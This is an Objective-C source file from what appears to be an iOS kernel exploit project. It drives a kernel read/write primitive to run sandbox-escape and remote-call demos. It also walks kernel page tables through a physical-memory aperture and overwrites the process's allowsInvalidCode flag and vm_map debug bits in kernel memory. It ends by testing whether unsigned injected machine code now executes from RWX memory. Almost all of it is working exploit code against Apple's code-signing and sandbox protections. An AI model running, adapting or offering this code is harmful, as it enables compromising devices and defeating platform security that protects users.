#import "bridging_header.h"
#import "demo_target.h"
#import "krw.h"
#import "krw_private.h"
#import "remotecall/duo_milestone.h"

#import <mach-o/loader.h>

#import <os/log.h>

static void DemoLog(NSString* line) {
    os_log_info(OS_LOG_DEFAULT, "[Demo] %{public}@", line);
    NSLog(@"[Demo] %@", line);
}

void DemoRun(BOOL remoteCall, void (^completion)(BOOL)) {
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      // The app chooses only the mode. KRW derives and validates every live address.
      int status = krw_init(^(NSString* line) {
        DemoLog(line);
      });
      if (status != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"krw_init failed: %@", krw_last_error()]);
          krw_deinit();
          finish(NO);
          return;
      }
      KRWInfo info = krw_info();
      DemoLog([NSString stringWithFormat:@"krw ready slide=%#llx base=%#llx", info.kernelSlide, info.kernelBase]);
      if (!remoteCall) {
          uint32_t magic = 0;
          BOOL passed = krw_kreadbuf(info.kernelBase, &magic, sizeof(magic)) == KRWStatusOK && magic == MH_MAGIC_64;
          DemoLog(passed ? @"KRW POC PASS" : [NSString stringWithFormat:@"KRW POC read failed: magic=%#x error=%@", magic, krw_last_error()]);
          if (krw_deinit() != KRWStatusOK) passed = NO;
          finish(passed);
          return;
      }
      NSString* error = nil;
      if (!RCDemoResolveTarget(&error)) {
          DemoLog([NSString stringWithFormat:@"RemoteCall layout resolution failed: %@", error ?: @"unknown error"]);
          krw_deinit();
          finish(NO);
          return;
      }
      NSError* remoteError = nil;
      BOOL passed = krw_duo_remote_call(^(NSString* line) { DemoLog(line); }, &remoteError);
      if (!passed) DemoLog([NSString stringWithFormat:@"RemoteCall failed: %@", remoteError.localizedDescription ?: @"unknown error"]);
      // An unsafe backend still owns live kernel state. Keep it intact until reboot.
      if (krw_duo_worker_io_quarantined()) {
          DemoLog(@"RemoteCall retained unsafe kernel state; reboot required");
          passed = NO;
      } else if (krw_deinit() != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"KRW cleanup failed: %@", krw_last_error()]);
          passed = NO;
      }
      finish(passed);
    });
}


void DemoRunSbxEscape(void (^completion)(BOOL passed)) {
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      int status = krw_init(^(NSString* line) { DemoLog(line); });
      if (status != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"SBX krw_init failed: %@", krw_last_error()]);
          krw_deinit();
          finish(NO);
          return;
      }
      KRWInfo info = krw_info();
      DemoLog([NSString stringWithFormat:@"SBX krw ready slide=%#llx base=%#llx", info.kernelSlide, info.kernelBase]);
      NSString* layoutErr = nil;
      if (!RCDemoResolveTarget(&layoutErr)) {
          DemoLog([NSString stringWithFormat:@"SBX RemoteCall layout failed: %@", layoutErr ?: @"unknown"]);
          krw_deinit();
          finish(NO);
          return;
      }
      DemoLog(@"SBX RemoteCall layout resolved OK");
      NSError* error = nil;
      BOOL passed = krw_duo_sbx_escape(^(NSString* line) { DemoLog(line); }, &error);
      if (!passed) DemoLog([NSString stringWithFormat:@"SBX ESCAPE FAILED: %@", error.localizedDescription ?: @"unknown"]);
      if (krw_duo_worker_io_quarantined()) {
          DemoLog(@"SBX RemoteCall retained unsafe state; restoring socket carrier anyway before exit");
          passed = NO;
      }
      if (krw_deinit() != KRWStatusOK) {
          DemoLog(@"SBX KRW cleanup failed");
          passed = NO;
      }
      if (passed) DemoLog(@"SBX ESCAPE PASS");
      finish(passed);
    });
}


void DemoRunSbxKrw(void (^completion)(BOOL passed)) {
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      int status = krw_init(^(NSString* line) { DemoLog(line); });
      if (status != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"SBK krw_init failed: %@", krw_last_error()]);
          krw_deinit();
          finish(NO);
          return;
      }
      NSString* layoutErr = nil;
      if (!RCDemoResolveTarget(&layoutErr)) {
          DemoLog([NSString stringWithFormat:@"SBK layout failed: %@", layoutErr ?: @"unknown"]);
          krw_deinit();
          finish(NO);
          return;
      }
      NSError* error = nil;
      BOOL passed = krw_duo_patch_sbx_krw(^(NSString* line) { DemoLog(line); }, &error);
      if (!passed) DemoLog([NSString stringWithFormat:@"SBX KRW ESCAPE FAILED: %@", error.localizedDescription ?: @"unknown"]);
      if (krw_deinit() != KRWStatusOK) {
          DemoLog(@"SBK KRW cleanup failed");
          passed = NO;
      }
      if (passed) DemoLog(@"SBX KRW ESCAPE PASS");
      finish(passed);
    });
}

#import <pthread.h>
#import <mach/mach.h>
#import <sys/mman.h>
#import <sys/stat.h>
#import <fcntl.h>
#import <sys/signal.h>
#import <setjmp.h>
#import <signal.h>
#import <errno.h>
#import <unistd.h>
#import <stdlib.h>
#import <string.h>

extern int csops(pid_t pid, unsigned int ops, void* useraddr, size_t usersize);
extern int ptrace(int request, pid_t pid, void* addr, int data);
extern void sys_icache_invalidate(void *addr, size_t size);

#define TXMP1_LOG(fmt, ...) do { \
    NSString* _l = [NSString stringWithFormat:(fmt), ##__VA_ARGS__]; \
    NSLog(@"[TXMP1] %@", _l); \
    fprintf(stdout, "[TXMP1] %s\n", [_l UTF8String]); fflush(stdout); \
} while (0)

static uint64_t P1nRd64(const uint8_t* p) { uint64_t v = 0; memcpy(&v, p, 8); return v; }
static BOOL TXMP1Read(uint64_t addr, void* out, size_t size) {
    if (size == 0) return YES;
    if (addr < 0xffff800000000000ULL) return NO;
    return krw_kreadbuf(addr, out, size) == KRWStatusOK;
}
static uint64_t TXMP1Read64(uint64_t addr) { uint64_t v = 0; TXMP1Read(addr, &v, 8); return v; }

// Physical aperture mapping (mirrors verified duo_milestone.m RCDuoApertureMapPhysical)
typedef struct {
    uint32_t vaBits;
    uint64_t table;
    unsigned rangeCount;
    uint64_t physStart[64];
    uint64_t virtStart[64];
    uint64_t pageCount[64];
} P1nApertureCache;

static uint64_t P1nMapPointer(uint64_t raw, uint32_t vaBits) {
    if (vaBits == 42 && raw != 0 && raw != UINT64_MAX && (raw >> 40) == 0xfffffdULL) return raw;
    return RCDemoPointerForAccess(raw);
}

static BOOL P1nApertureMapPhysical(P1nApertureCache* cache, const KRWKernelLayout* klayout, uint64_t slide, uint64_t phys, uint64_t* aliasOut) {
    if (!cache->table) {
        uint64_t tblRaw = 0;
        if (krw_kreadbuf(klayout->socketApertureTablePointer + slide, &tblRaw, 8) != KRWStatusOK || !tblRaw) return NO;
        cache->table = P1nMapPointer(tblRaw, cache->vaBits);
    }
    if (!cache->rangeCount) {
        uint64_t cntPtr = 0, cnt = 0;
        if (krw_kreadbuf(klayout->socketApertureCountPointer + slide, &cntPtr, 8) != KRWStatusOK || !cntPtr) return NO;
        uint64_t cntAccess = RCDemoPointerForAccess(cntPtr);
        if (krw_kreadbuf(cntAccess, &cnt, 8) != KRWStatusOK || !cnt || cnt > 64) return NO;
        cache->rangeCount = (unsigned)cnt;
    }
    for (unsigned pass = 0; pass < 2; ++pass) {
        unsigned startIdx = pass == 0 ? 0 : 1;
        unsigned endIdx = pass == 0 ? 1 : cache->rangeCount;
        for (unsigned i = startIdx; i < endIdx; ++i) {
            uint64_t entry = cache->table + (uint64_t)i * 24;
            uint64_t ps = cache->physStart[i], pc = cache->pageCount[i], vs = cache->virtStart[i];
            if (!pc) {
                if (krw_kreadbuf(entry, &ps, 8) != KRWStatusOK || krw_kreadbuf(entry + 16, &pc, 8) != KRWStatusOK) continue;
                cache->physStart[i] = ps;
                cache->pageCount[i] = pc;
            }
            if (!ps || !pc || pc > 0x100000) continue;
            if (phys < ps || phys >= ps + pc * 0x4000ULL) continue;
            if (!vs) {
                uint64_t vsRaw = 0;
                if (krw_kreadbuf(entry + 8, &vsRaw, 8) != KRWStatusOK || !vsRaw) return NO;
                vs = P1nMapPointer(vsRaw, cache->vaBits);
                cache->virtStart[i] = vs;
            }
            *aliasOut = vs + (phys - ps);
            return YES;
        }
    }
    return NO;
}

typedef struct {
    uint64_t l1, l2, l3;
    uint64_t rootVA;
    int im0Used;
    int ok;
} P1nWalk;

static P1nWalk P1nWalkKernelVA(uint64_t rootVA, uint64_t va, uint32_t vaBits, P1nApertureCache* cache, KRWKernelLayout* kl, uint64_t slide) {
    P1nWalk w; memset(&w, 0, sizeof(w));
    w.rootVA = rootVA;
    const uint64_t tableMask = 0x0000ffffffffc000ULL;
    const uint64_t masksTry[3] = {0x7ULL, 0x3fULL, 0x7fULL};
    for (int mtry = 0; mtry < 3; mtry++) {
        uint64_t im0 = masksTry[mtry];
        uint64_t im[3] = {im0, 0x7ffULL, 0x7ffULL};
        const unsigned shifts[3] = {36, 25, 14};
        uint64_t table = rootVA;
        BOOL good = YES;
        uint64_t lv[3] = {0, 0, 0};
        for (int level = 0; level < 3; level++) {
            uint64_t idx = (va >> shifts[level]) & im[level];
            uint64_t leaf = 0;
            if (krw_kreadbuf(table + idx * 8, &leaf, 8) != KRWStatusOK || (leaf & 3) != 3) { good = NO; break; }
            lv[level] = leaf;
            if (level < 2) {
                uint64_t alias = 0;
                if (!P1nApertureMapPhysical(cache, kl, slide, leaf & tableMask, &alias)) { good = NO; break; }
                table = alias;
            }
        }
        if (good) {
            w.l1 = lv[0]; w.l2 = lv[1]; w.l3 = lv[2]; w.im0Used = (int)im0; w.ok = 1;
            return w;
        }
    }
    (void)vaBits;
    return w;
}

static sigjmp_buf gP1nJmp;
static void P1nSigHandler(int sig) { siglongjmp(gP1nJmp, sig); }

static void P1nPostExecTests(uint64_t mapAddr) {
    struct sigaction sa; memset(&sa, 0, sizeof(sa)); sa.sa_handler = P1nSigHandler;
    sigaction(SIGSEGV, &sa, NULL); sigaction(SIGBUS, &sa, NULL); sigaction(SIGILL, &sa, NULL);
    uint32_t csf0 = 0; csops(getpid(), 0, &csf0, 4);
    TXMP1_LOG(@"POSTEXEC start csflags(csops)=%#x map=%#llx", csf0, (unsigned long long)mapAddr);
    uint32_t code[2] = {0xd2800540u, 0xd65f03c0u}; // mov x0, #42; ret
    for (int t = 0; t < 4; t++) {
        if (sigsetjmp(gP1nJmp, 1) != 0) { TXMP1_LOG(@"POSTEXEC test %d caught signal", t); continue; }
        if (t == 0) {
            void* p = mmap(NULL, 0x4000, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANON, -1, 0);
            if (p == MAP_FAILED) { TXMP1_LOG(@"POSTEXEC t0 RW mmap failed errno=%d", errno); continue; }
            memcpy(p, code, 8); sys_icache_invalidate(p, 8);
            int mr = mprotect(p, 0x4000, PROT_READ | PROT_EXEC); int me = errno;
            TXMP1_LOG(@"POSTEXEC t0 anon mprotect RX ret=%d errno=%d", mr, me);
            if (mr == 0) TXMP1_LOG(@"POSTEXEC t0 CALL ret=%d (42=WIN)", ((int(*)(void))p)());
        } else if (t == 1) {
            void* rwx = mmap(NULL, 0x4000, PROT_READ | PROT_WRITE | PROT_EXEC, MAP_PRIVATE | MAP_ANON, -1, 0);
            int re = errno;
            TXMP1_LOG(@"POSTEXEC t1 RWX mmap=%p errno=%d", rwx, re);
            if (rwx != MAP_FAILED) { memcpy(rwx, code, 8); sys_icache_invalidate(rwx, 8); TXMP1_LOG(@"POSTEXEC t1 CALL ret=%d (42=WIN)", ((int(*)(void))rwx)()); }
        } else if (t == 2) {
            // Unsigned tmp file mapping RWX after allowsInvalidCode=1
            char path[1200];
            NSString* td = NSTemporaryDirectory();
            snprintf(path, sizeof(path), "%s/p1n_unsigned_%u.bin", [td UTF8String], (unsigned int)getpid());
            uint8_t blob[0x4000]; memset(blob, 0, sizeof(blob)); memcpy(blob, code, 8);
            int fd = open(path, O_RDWR | O_CREAT | O_TRUNC, 0644);
            if (fd >= 0) {
                write(fd, blob, sizeof(blob)); unlink(path);
                void* m = mmap(NULL, 0x4000, PROT_READ | PROT_WRITE | PROT_EXEC, MAP_PRIVATE, fd, 0);
                int me2 = errno;
                close(fd);
                TXMP1_LOG(@"POSTEXEC t2 tmp file RWX mmap=%p errno=%d", m, me2);
                if (m != MAP_FAILED) TXMP1_LOG(@"POSTEXEC t2 CALL ret=%d (42=WIN)", ((int(*)(void))m)());
            } else TXMP1_LOG(@"POSTEXEC t2 open tmp failed errno=%d", errno);
        } else if (t == 3) {
            int pr = ptrace(0 /* PT_TRACE_ME */, getpid(), NULL, 0);
            TXMP1_LOG(@"POSTEXEC t3 ptrace(PT_TRACE_ME) ret=%d errno=%d", pr, errno);
        }
    }
}

void DemoRunTxmProbe1(void (^completion)(BOOL passed)) {
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      TXMP1_LOG(@"TXMP1 PROBE START v1q (hardened verified socket setup + krw_init retries + direct allowsInvalidCode write)");
      int st = -1;
      for (int attempt = 0; attempt < 8; attempt++) {
          st = krw_init(^(NSString* line) { TXMP1_LOG(@"krw: %@", line); });
          if (st == KRWStatusOK) break;
          TXMP1_LOG(@"krw_init attempt %d failed cleanly: %@ — deinit & retry after 3s", attempt, krw_last_error());
          krw_deinit();
          sleep(3);
      }
      if (st != KRWStatusOK) {
          TXMP1_LOG(@"krw_init failed cleanly after 8 attempts");
          int ds0 = krw_deinit();
          TXMP1_LOG(@"TXMP1 DONE krw_deinit=%d krw_init_clean_fail", ds0);
          finish(NO);
          return;
      }
      KRWInfo info = krw_info();
      TXMP1_LOG(@"krw ready slide=%#llx base=%#llx", info.kernelSlide, info.kernelBase);
      if (!RCDemoResolveTarget(nil)) {
          int dsl = krw_deinit();
          TXMP1_LOG(@"TXMP1 DONE krw_deinit=%d layout_fail", dsl);
          finish(NO);
          return;
      }
      uint64_t selfProc = 0, selfTask = 0, firstThread = 0, firstTro = 0; uint32_t firstCtid = 0;
      RCDemoResolveProcByPID(getpid(), &selfProc);
      RCDemoResolveTaskForProc(selfProc, &selfTask, &firstThread, &firstTro, &firstCtid);
      uint64_t map = RCDemoPointerForAccess(TXMP1Read64(selfTask + 0x28));
      uint64_t pmap = RCDemoPointerForAccess(TXMP1Read64(map + 0x58));
      uint64_t txmAS = RCDemoPointerForAccess(TXMP1Read64(pmap + 0x88));
      uint64_t procRO = RCDemoPointerForAccess(TXMP1Read64(selfProc + 0x18));
      uint16_t type24 = 0xffff; TXMP1Read(txmAS + 0x24, &type24, 2);
      uint64_t origQAllow = TXMP1Read64(txmAS + 0x30);
      uint32_t csflags0 = 0; TXMP1Read(procRO + 0x24, &csflags0, 4);
      TXMP1_LOG(@"addrs txmAS=%#llx pmap=%#llx map=%#llx procRO=%#llx type24=%u allowQ0=%#llx csflags=%#x",
                (unsigned long long)txmAS, (unsigned long long)pmap, (unsigned long long)map,
                (unsigned long long)procRO, type24, (unsigned long long)origQAllow, csflags0);

      KRWKernelLayout kl = {0};
      BOOL klOK = (krw_resolved_layout(&kl) == KRWStatusOK);
      uint32_t vaBits = RCDemoCurrentLayout()->kernel_va_bits;
      P1nApertureCache cache; memset(&cache, 0, sizeof(cache));
      cache.vaBits = vaBits;

      // kernel_pmap static struct unslid VA 0xfffffff00ad4cc50 -> +slide; [kpmap+0] = tte VA
      uint64_t kpmap = 0xfffffff00ad4cc50ULL + info.kernelSlide;
      uint64_t kp0 = TXMP1Read64(kpmap + 0), kp8 = TXMP1Read64(kpmap + 8);
      TXMP1_LOG(@"kernel_pmap VA=%#llx [kp+0]=%#llx [kp+8]=%#llx klOK=%d vaBits=%u apertureTbl=%#llx apCnt=%#llx",
                (unsigned long long)kpmap, (unsigned long long)kp0, (unsigned long long)kp8, klOK, vaBits,
                (unsigned long long)kl.socketApertureTablePointer, (unsigned long long)kl.socketApertureCountPointer);

      uint64_t rootVA = P1nMapPointer(kp0, vaBits);
      P1nWalk wTx = P1nWalkKernelVA(rootVA, txmAS, vaBits, &cache, &kl, info.kernelSlide);
      if (!wTx.ok) {
          // Try kp8 as root VA or physical mapped via aperture
          uint64_t alt = P1nMapPointer(kp8, vaBits);
          wTx = P1nWalkKernelVA(alt, txmAS, vaBits, &cache, &kl, info.kernelSlide);
          if (wTx.ok) rootVA = alt;
          else {
              uint64_t paRoot = kp8 & 0x0000ffffffffc000ULL, aliasRoot = 0;
              if (P1nApertureMapPhysical(&cache, &kl, info.kernelSlide, paRoot, &aliasRoot)) {
                  wTx = P1nWalkKernelVA(aliasRoot, txmAS, vaBits, &cache, &kl, info.kernelSlide);
                  if (wTx.ok) rootVA = aliasRoot;
              }
          }
      }
      TXMP1_LOG(@"WALK txmAS ok=%d rootVA=%#llx im0=%#x l1=%#llx l2=%#llx l3=%#llx (L3 AP=%llu bits=%#llx)",
                wTx.ok, (unsigned long long)rootVA, wTx.im0Used, (unsigned long long)wTx.l1,
                (unsigned long long)wTx.l2, (unsigned long long)wTx.l3,
                (unsigned long long)((wTx.l3 >> 6) & 3), (unsigned long long)wTx.l3);

      if (wTx.ok) {
          P1nWalk wMap = P1nWalkKernelVA(rootVA, pmap, vaBits, &cache, &kl, info.kernelSlide);
          P1nWalk wRO = P1nWalkKernelVA(rootVA, procRO + 0x24, vaBits, &cache, &kl, info.kernelSlide);
          TXMP1_LOG(@"WALK ctrl pmap(RW exp) L3=%#llx AP=%llu ok=%d | procRO(csflags RO exp) L3=%#llx AP=%llu ok=%d",
                    (unsigned long long)wMap.l3, (unsigned long long)((wMap.l3 >> 6) & 3), wMap.ok,
                    (unsigned long long)wRO.l3, (unsigned long long)((wRO.l3 >> 6) & 3), wRO.ok);

          uint64_t pageMask = 0x3fffULL, tableMask = 0x0000ffffffffc000ULL;
          uint64_t physPage = wTx.l3 & tableMask;
          uint64_t aliasBase = 0;
          BOOL apOK = P1nApertureMapPhysical(&cache, &kl, info.kernelSlide, physPage, &aliasBase);
          uint64_t offInPage = txmAS & pageMask;
          uint64_t aliasTx = aliasBase + offInPage;
          uint64_t aliasAllowAddr = aliasTx + 0x30;
          uint64_t viaAliasQ = 0;
          BOOL readViaAliasOK = apOK ? TXMP1Read(aliasAllowAddr, &viaAliasQ, 8) : NO;
          // Also verify aliasTx matches txmAS first 8 bytes
          uint64_t origTx0 = TXMP1Read64(txmAS), aliasTx0 = 0;
          if (apOK) TXMP1Read(aliasTx, &aliasTx0, 8);
          TXMP1_LOG(@"APERTURE physPage=%#llx apOK=%d aliasBase=%#llx aliasTx=%#llx origTx0=%#llx aliasTx0=%#llx origAllowQ=%#llx aliasAllowQ=%#llx readOK=%d",
                    (unsigned long long)physPage, apOK, (unsigned long long)aliasBase, (unsigned long long)aliasTx,
                    (unsigned long long)origTx0, (unsigned long long)aliasTx0, (unsigned long long)origQAllow,
                    (unsigned long long)viaAliasQ, readViaAliasOK);

          P1nWalk wAlias; memset(&wAlias, 0, sizeof(wAlias));
          if (apOK) wAlias = P1nWalkKernelVA(rootVA, aliasAllowAddr, vaBits, &cache, &kl, info.kernelSlide);
          TXMP1_LOG(@"WALK aliasAllow L3=%#llx AP=%llu ok=%d", (unsigned long long)wAlias.l3, (unsigned long long)((wAlias.l3 >> 6) & 3), wAlias.ok);

          uint8_t allowAfter = 0;
          TXMP1Read(txmAS + 0x30, &allowAfter, 1);
          BOOL directWriteAttempted = NO;
          // v1p: direct KRW write of allowsInvalidCode byte at txmAS+0x30 (L3 PTE AP bit7=0 => EL1 RW)
          uint64_t origQFresh = TXMP1Read64(txmAS + 0x30);
          uint64_t newQ = (origQFresh & ~0xffULL) | 1ULL;
          TXMP1_LOG(@"PRE-DIRECT-AS-WRITE addr=%#llx origQ=%#llx newQ=%#llx txmAS_L3=%#llx (bit7 AP_RO=%llu)",
                    (unsigned long long)(txmAS + 0x30), (unsigned long long)origQFresh, (unsigned long long)newQ,
                    (unsigned long long)wTx.l3, (unsigned long long)((wTx.l3 >> 7) & 1));
          int ws = krw_kwrite64_exact_noreadback(txmAS + 0x30, newQ);
          uint64_t afterQ = 0; TXMP1Read(txmAS + 0x30, &afterQ, 8);
          uint8_t abByte = 0; TXMP1Read(txmAS + 0x30, &abByte, 1);
          allowAfter = abByte;
          TXMP1_LOG(@"POST-DIRECT-AS-WRITE ws=%d afterQ=%#llx allowByte=%u", ws, (unsigned long long)afterQ, allowAfter);

          // Set vm_map debug flags if allowByte==1 (ordinary RW vm_map struct)
          if (allowAfter & 1) {
              uint64_t f8q = TXMP1Read64(map + 0xf8);
              uint64_t newF8 = (f8q | 0x800ULL) & ~0x4ULL;
              if (f8q != newF8) krw_kwrite64_exact_noreadback(map + 0xf8, newF8);
              TXMP1_LOG(@"set vm_map+0xf8 %#llx -> %#llx", (unsigned long long)f8q, (unsigned long long)TXMP1Read64(map + 0xf8));
          }

          int ds = krw_deinit();
          TXMP1_LOG(@"TXMP1 DONE krw_deinit=%d allowByte=%u directTried=%d PASS", ds, allowAfter, directWriteAttempted);
          if ((allowAfter & 1) && ds == KRWStatusOK) {
              P1nPostExecTests(map);
          }
          finish(ds == KRWStatusOK);
          return;
      }

      int ds = krw_deinit();
      TXMP1_LOG(@"TXMP1 DONE krw_deinit=%d walk_failed PASS", ds);
      finish(ds == KRWStatusOK);
    });
}
